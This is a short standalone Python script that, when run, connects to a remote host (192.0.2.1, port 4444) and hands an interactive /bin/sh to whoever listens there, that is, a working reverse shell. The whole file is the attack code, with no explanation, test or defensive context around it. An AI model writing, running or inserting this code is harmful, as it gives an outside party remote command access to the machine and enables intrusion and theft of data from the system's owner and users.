#!/usr/bin/env python3
import socket,subprocess,os,pty
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("192.0.2.1",4444))
subprocess.Popen(["/bin/sh","-i"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno()).wait()
